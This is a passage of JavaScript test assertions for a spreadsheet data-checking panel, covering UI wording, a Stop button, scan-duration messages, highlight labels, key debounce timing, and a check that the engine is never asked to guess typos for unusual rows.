  assert.ok(html.includes("Flag a number below the first box or above the second.") && html.includes(">Use automatic limits</button>"), "P-35: the editor's plain words");
  // P-28: Stop on the progress line
  assert.ok(/<p id="busy-line">[\s\S]*<button id="stop-scan" class="link-btn" hidden>Stop<\/button><\/p>/.test(html), "P-28: Stop on the progress line");
  // P-14: the note's third button
  assert.ok(/<div id="live-note"[\s\S]*?id="live-more"/.test(html), "P-14: the note offers a next step");
}
// P-32: how long a scan took goes in the summary's line
assert.equal(checkedIn(1), "Checked in 1 second.");
assert.equal(checkedIn(12), "Checked in 12 seconds.");
// P-15: a list made on another tab says so
assert.equal(otherTabSaid("Sales", "Budget"), "This list is for Sales. Find problems checks Budget.");
assert.equal(otherTabSaid("Sales", "Sales"), "");
// P-38: the highlights button says what it will do
assert.deepEqual([highlightWord(true), highlightWord(false)], ["Remove highlights", "Show highlights again"]);
// P-27: arrow keys check once, a moment after the last one
assert.ok(KEY_WAIT >= 400 && KEY_WAIT <= 1000);

// AH-259: a card for an unusual value gets no value guessed by the engine (it was wrong 73 of 73 on real tables)
assert.equal(fixFeature.suggestTypo, undefined, "AH-259: the pane never asks the engine to guess a typo for an unusual row");

console.log("panel self-check passed");
